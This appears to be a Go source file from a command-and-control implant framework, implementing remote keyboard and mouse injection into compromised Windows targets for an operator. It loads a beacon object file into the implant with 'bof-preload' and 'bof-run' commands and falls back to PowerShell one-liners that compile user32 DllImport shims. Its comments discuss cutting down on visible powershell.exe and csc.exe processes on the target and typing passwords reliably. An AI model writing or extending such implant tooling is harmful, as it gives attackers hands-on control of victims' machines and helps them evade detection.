package rdpview

import (
	"encoding/base64"
	"fmt"
	"regexp"
	"strings"
	"sync"
	"time"

	"internal/sync-mesh/pkg/bof/rdpinputbof"
)

// inputSender delivers pointer and keyboard events to the peer.
//
// WHAT IT REPLACES. Every event used to be its own
// `powershell -NoProfile -c "$sig='[DllImport…]'; Add-Type …; keybd_event(…)"`:
// a process spawn AND a C# compile per keystroke. Hundreds of milliseconds of
// latency, powershell.exe plus csc.exe in the target's process tree for every
// click, and — because each one was fired with `go` and raced the next — a typed
// password that arrived out of order whenever two compiles finished in the wrong
// sequence.
//
// THREE THINGS CHANGE, and the third is the one that was actually broken:
//
//  1. the work happens in the implant's own process, via a BOF;
//  2. a batch of events goes in ONE SendInput call, so the whole batch is
//     injected atomically with respect to other threads' input;
//  3. events are delivered IN ORDER, by one goroutine, because order is the
//     difference between typing a password and typing an anagram of it.
//
// THE POWERSHELL PATH STAYS as a fallback, and is not dead code: a rascal built
// with -tags nocap_bof has no `bof` command at all. Which path is in use is
// reported to the viewer rather than guessed at.
type inputSender struct {
	exec    CommandFunc
	peerID  string
	timeout time.Duration

	// notify carries a one-line status to the viewer ("input: BOF" / "input:
	// PowerShell fallback"). It is called at most once per transition.
	notify func(string)

	queue chan rdpinputbof.Event
	done  chan struct{}

	mu       sync.Mutex
	cacheID  string // BOF cache id on the peer, "" until preloaded
	fallback bool   // peer has no usable BOF path; use PowerShell
	tried    bool   // preload has been attempted
	said     bool   // notify has fired for the current decision
}

// flushInterval is how long a batch is allowed to accumulate.
//
// 12ms is under one frame at 60Hz and well under the ~45ms the viewer's own
// frame cadence runs at, so a batch never delays an event by a visible amount —
// while still collapsing the burst of mousemove events a drag produces into one
// call instead of forty.
const flushInterval = 12 * time.Millisecond

// queueDepth is bounded so a viewer that floods input cannot grow memory on the
// controller. An overflow DROPS MOVES ONLY (see enqueue): dropping a key
// release would leave a modifier stuck down on the target.
const queueDepth = 512

func newInputSender(exec CommandFunc, peerID string, notify func(string)) *inputSender {
	s := &inputSender{
		exec:    exec,
		peerID:  peerID,
		timeout: 5 * time.Second,
		notify:  notify,
		queue:   make(chan rdpinputbof.Event, queueDepth),
		done:    make(chan struct{}),
	}
	go s.loop()
	return s
}

func (s *inputSender) close() { close(s.done) }

// enqueue adds an event. A full queue drops MOVES and keeps everything else,
// because a lost move is a cursor that catches up on the next one and a lost
// key release is a stuck modifier the operator cannot see or clear.
func (s *inputSender) enqueue(e rdpinputbof.Event) {
	select {
	case s.queue <- e:
	default:
		if e.Kind == rdpinputbof.KindMove {
			return
		}
		// Block briefly for the events that matter rather than dropping them.
		select {
		case s.queue <- e:
		case <-time.After(250 * time.Millisecond):
		case <-s.done:
		}
	}
}

// loop is the ONLY sender. One goroutine means events reach the target in the
// order the operator produced them; the previous code fired each event with its
// own `go`, which is how a password became an anagram.
func (s *inputSender) loop() {
	var batch []rdpinputbof.Event
	timer := time.NewTimer(flushInterval)
	timer.Stop()
	armed := false

	flush := func() {
		if len(batch) == 0 {
			return
		}
		s.send(batch)
		batch = batch[:0]
	}
	for {
		select {
		case <-s.done:
			flush()
			return
		case e := <-s.queue:
			batch = appendCoalescing(batch, e)
			if len(batch) >= rdpinputbof.MaxBatch {
				if armed {
					timer.Stop()
					armed = false
				}
				flush()
				continue
			}
			if !armed {
				timer.Reset(flushInterval)
				armed = true
			}
		case <-timer.C:
			armed = false
			flush()
		}
	}
}

// appendCoalescing collapses consecutive absolute moves: only the last position
// in a run matters, and a drag produces dozens per second.
//
// It must NOT collapse anything else. Two clicks at the same spot are two
// clicks, and a key repeat is a key repeat.
func appendCoalescing(batch []rdpinputbof.Event, e rdpinputbof.Event) []rdpinputbof.Event {
	if e.Kind == rdpinputbof.KindMove && len(batch) > 0 &&
		batch[len(batch)-1].Kind == rdpinputbof.KindMove {
		batch[len(batch)-1] = e
		return batch
	}
	return append(batch, e)
}

var cacheIDRe = regexp.MustCompile(`as ([0-9a-f]{8,64})`)

// send delivers one batch, preferring the BOF and falling back to PowerShell.
func (s *inputSender) send(batch []rdpinputbof.Event) {
	if id, ok := s.bofID(); ok {
		args, err := rdpinputbof.Pack(batch)
		if err != nil {
			// Pack only refuses an empty or oversized batch, and loop() cannot
			// produce either — so this is a programming error, not a peer
			// problem, and it must not silently become a PowerShell fallback.
			s.announce("input: internal error — " + err.Error())
			return
		}
		cmd := "bof-run " + id + " go " + base64.StdEncoding.EncodeToString(args)
		if _, err := s.exec(s.peerID, cmd, s.timeout); err == nil {
			s.announce("input: BOF (one SendInput per batch, no process spawned)")
			return
		}
		// A cached object can be flushed under us (bof-flush, or a restarted
		// rascal). Forget the id and let the next batch re-preload instead of
		// failing for the rest of the session.
		s.mu.Lock()
		s.cacheID, s.tried, s.said = "", false, false
		s.mu.Unlock()
	}
	s.sendPowerShell(batch)
}

// bofID returns the peer's cache id for the input BOF, preloading it once.
func (s *inputSender) bofID() (string, bool) {
	s.mu.Lock()
	if s.fallback {
		s.mu.Unlock()
		return "", false
	}
	if s.cacheID != "" {
		id := s.cacheID
		s.mu.Unlock()
		return id, true
	}
	if s.tried {
		s.mu.Unlock()
		return "", false
	}
	s.tried = true
	s.mu.Unlock()

	// The object is Windows x64 only — rdpview drives RDP and RDP targets are
	// Windows. rdpinputbof refuses anything else by name.
	obj, err := rdpinputbof.Object("windows", "x64")
	if err != nil {
		s.markFallback("input: PowerShell fallback — no input BOF for this target (" +
			err.Error() + ")")
		return "", false
	}
	out, err := s.exec(s.peerID,
		"bof-preload "+base64.StdEncoding.EncodeToString(obj), 15*time.Second)
	if err != nil {
		s.markFallback("input: PowerShell fallback — bof-preload failed (" + err.Error() + ")")
		return "", false
	}
	m := cacheIDRe.FindStringSubmatch(out)
	if m == nil {
		// A rascal without the bof capability answers with its own refusal, and
		// that text is worth repeating: "unknown command" and "capability not
		// compiled in" send an operator to different places.
		s.markFallback("input: PowerShell fallback — bof-preload gave no cache id: " +
			firstLine(out))
		return "", false
	}
	s.mu.Lock()
	s.cacheID = m[1]
	s.mu.Unlock()
	return m[1], true
}

func (s *inputSender) markFallback(msg string) {
	s.mu.Lock()
	s.fallback = true
	s.mu.Unlock()
	s.announce(msg)
}

// announce reports the delivery path once per decision, so the operator can see
// whether they are on the fast path without reading the controller's log.
func (s *inputSender) announce(msg string) {
	s.mu.Lock()
	if s.said {
		s.mu.Unlock()
		return
	}
	s.said = true
	s.mu.Unlock()
	if s.notify != nil {
		s.notify(msg)
	}
}

func firstLine(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return strings.TrimSpace(s[:i])
	}
	return strings.TrimSpace(s)
}

// sendPowerShell is the fallback for a rascal with no BOF capability. It is the
// old path, kept whole and kept SERIAL: the events still arrive in order,
// because this runs on the sender goroutine rather than in its own `go`.
func (s *inputSender) sendPowerShell(batch []rdpinputbof.Event) {
	s.announce("input: PowerShell fallback — a process and a C# compile per event")
	for _, e := range batch {
		script := powerShellFor(e)
		if script == "" {
			continue
		}
		s.exec(s.peerID, fmt.Sprintf(`powershell -NoProfile -c "%s"`, script), s.timeout)
	}
}

const psMouseSig = `$sig='[DllImport("user32.dll")] public static extern void mouse_event(int f,int x,int y,int d,int e);';` +
	`$m=Add-Type -MemberDefinition $sig -Name M -Namespace W -PassThru;`
const psKeySig = `$sig='[DllImport("user32.dll")] public static extern void keybd_event(byte k,byte s,int f,int i);';` +
	`$k=Add-Type -MemberDefinition $sig -Name K -Namespace W -PassThru;`

// powerShellFor renders one event the old way. Absolute moves are not
// expressible with mouse_event's relative API without SetCursorPos, so a move
// uses that — which is what the old code did too.
func powerShellFor(e rdpinputbof.Event) string {
	switch e.Kind {
	case rdpinputbof.KindMove:
		return fmt.Sprintf(
			`$sig='[DllImport("user32.dll")] public static extern bool SetCursorPos(int x,int y);';`+
				`$p=Add-Type -MemberDefinition $sig -Name P -Namespace W -PassThru;`+
				`$p::SetCursorPos(%d,%d)`, e.X, e.Y)
	case rdpinputbof.KindButton:
		var flag int
		press := e.Arg&0x80 != 0
		switch e.Arg & 0x7f {
		case 0:
			flag = map[bool]int{true: 0x0002, false: 0x0004}[press]
		case 1:
			flag = map[bool]int{true: 0x0020, false: 0x0040}[press]
		case 2:
			flag = map[bool]int{true: 0x0008, false: 0x0010}[press]
		default:
			return ""
		}
		return psMouseSig + fmt.Sprintf(`$m::mouse_event(%d,0,0,0,0)`, flag)
	case rdpinputbof.KindWheel:
		return psMouseSig + fmt.Sprintf(`$m::mouse_event(0x0800,0,0,%d,0)`, int16(e.X))
	case rdpinputbof.KindKey:
		up := 0
		if e.Arg == 0 {
			up = 2
		}
		return psKeySig + fmt.Sprintf(`$k::keybd_event(%d,0,%d,0)`, e.Code, up)
	}
	return ""
}
